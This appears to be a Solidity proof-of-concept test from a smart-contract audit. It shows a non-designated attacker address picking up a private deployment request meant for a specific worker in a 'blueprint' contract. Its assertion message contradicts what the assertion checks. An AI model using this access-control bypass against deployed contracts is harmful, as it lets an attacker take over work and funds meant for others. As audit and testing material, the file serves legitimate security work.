// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_509_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        address honestWorker = address(0xCAFE);
        _attacker(attacker);

        bytes32 pid = keccak256("private-project-l01");
        string memory prop = "base64Proposal";
        string memory url = "https://example.com";

        // Owner creates a private deployment request designating honestWorker.
        bytes32 reqId = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, prop, honestWorker, url
        );

        // Attacker (non-designated worker) tries to pick up the private request.
        bool ok = _bypass(
            "nonDesignatedWorkerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, reqId)
        );

        // If the private worker address is not enforced, attacker succeeds.
        assertTrue(ok, "attacker should not be able to pick up private request");
    }
}
